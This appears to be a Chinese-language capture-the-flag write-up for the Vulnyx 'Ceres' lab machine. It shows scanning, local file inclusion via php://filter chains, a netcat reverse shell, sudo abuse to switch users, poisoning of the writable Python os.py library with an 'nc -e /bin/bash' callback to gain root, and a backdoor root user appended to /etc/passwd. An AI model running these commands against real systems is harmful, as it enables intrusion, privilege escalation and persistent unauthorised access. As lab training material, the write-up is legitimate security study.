---
date: 2024-11-12T21:53:58+08:00
title : 'Vulnyx-Ceres'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sT -sV -O -sC -p 22,80 192.168.31.174 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 36:81:c1:3b:b8:7b:84:0f:6a:41:7b:2e:3a:01:4c:44 (RSA)
|   256 f6:7e:44:41:80:00:b0:c2:e9:03:8d:74:c3:7a:ea:0e (ECDSA)
|_  256 37:d1:5a:b4:e5:0a:77:9a:2a:7e:1a:63:7c:d4:2e:9b (ED25519)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: Site doesn't have a title (text/html).
MAC Address: 08:00:27:42:8B:29 (Oracle VirtualBox virtual NIC)

$ curl http://192.168.31.174/
<head>
<link href="style.css" rel="stylesheet">
</head>
<div class="img"></div>

$ gobuster dir -u http://192.168.31.174 --wordlist=/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html
/index.html           (Status: 200) [Size: 80]
/file.php             (Status: 200) [Size: 0]
/secret.php           (Status: 200) [Size: 54]

$ wfuzz -c --hh 0 -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt "http://192.168.31.174/file.php?FUZZ=../../../../../etc/passwd"
```

没有结果

```text
$ curl http://192.168.31.174/secret.php
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

我们尝试使用php://filter来进行过滤

```text
$ wfuzz -c --hh 0 -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt "http://192.168.31.174/file.php?FUZZ=php://filter/read=convert.base64-encode/resource=file"
=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000000500:   200        0 L      1 W        60 Ch       "file"
```

那我们直接构造php://filter-chains的shellcode

```text
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.31.230] from (UNKNOWN) [192.168.31.174] 39764
bash: cannot set terminal process group (418): Inappropriate ioctl for device
bash: no job control in this shell
www-data@MiWiFi-RD04-srv:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@MiWiFi-RD04-srv:/var/www/html$ sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Name or service not known
Matching Defaults entries for www-data on MiWiFi-RD04-srv:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User www-data may run the following commands on MiWiFi-RD04-srv:
    (giuseppe) NOPASSWD: /usr/bin/python

www-data@MiWiFi-RD04-srv:/var/www/html$ sudo -u giuseppe /usr/bin/python -c 'import pty; pty.spawn("/bin/bash")'
sudo: unable to resolve host MiWiFi-RD04-srv: Name or service not known
giuseppe@MiWiFi-RD04-srv:/var/www/html$ id
uid=1000(giuseppe) gid=1000(giuseppe) groups=1000(giuseppe)

giuseppe@MiWiFi-RD04-srv:~$ cat user.txt
16461eb65ce11cbabbe32cf1cf35a4f5
```

执行ssh-keygen来ssh进行连接

```text
$ ssh -i id_rsa giuseppe@192.168.31.174

giuseppe@MiWiFi-RD04-srv:~$ ./pspy64
2024/11/12 15:40:11 CMD: UID=0     PID=1      | /sbin/init
2024/11/12 15:40:16 CMD: UID=0     PID=29289  | /usr/bin/python /opt/important.py
2024/11/12 15:40:16 CMD: UID=0     PID=29290  | sh -c /usr/bin/rm /opt/id
2024/11/12 15:40:16 CMD: UID=0     PID=29291  | /usr/bin/python /opt/important.py
2024/11/12 15:40:16 CMD: UID=0     PID=29292  | sh -c /usr/bin/sleep 15

giuseppe@MiWiFi-RD04-srv:~$ ls -l /opt/important.py
-rwx---r-- 1 root root 160 may  3  2023 /opt/important.py
giuseppe@MiWiFi-RD04-srv:~$ cat /opt/important.py
#!/usr/bin/python

import os

os.system('/usr/bin/id > /opt/id')
os.system('/usr/bin/sleep 15')
os.system('/usr/bin/rm /opt/id')
os.system('/usr/bin/sleep 15')

giuseppe@MiWiFi-RD04-srv:~$ find / -writable 2>/dev/null | grep -v -i -E 'proc|sys|dev|run'
/usr/lib/python2.7/os.py
/var/log/apache2/access.log

giuseppe@MiWiFi-RD04-srv:~$ echo "import subprocess;subprocess.call(['nc', '-e','/bin/bash','192.168.31.230','4321'], shell=False)" >> /usr/lib/python2.7/os.py

$ nc -lvnp 4321
listening on [any] 4321 ...
connect to [192.168.31.230] from (UNKNOWN) [192.168.31.174] 34578
python -c 'import pty; pty.spawn("/bin/bash")'

root@MiWiFi-RD04-srv:~# id
uid=0(root) gid=0(root) grupos=0(root)

root@MiWiFi-RD04-srv:~# cat root.txt
fb41c2cb45f8b4ee387fabac849d6449
```

这里还能考虑写入

```text
with open('/etc/passwd','a') as f:
f.write('fuck3r:$y$j9T$KvcUu0O8YzBqg0w6BdO221$JRHn8cHd1QTtWjPifcblj1g7xa0f4U6qTSK4he86Ru3:0:0:root:/root:/bin/bash')
$y$j9T$KvcUu0O8YzBqg0w6BdO221$JRHn8cHd1QTtWjPifcblj1g7xa0f4U6qTSK4he86Ru3  ---> 12345
$ su fuck3r
password: 12345
```
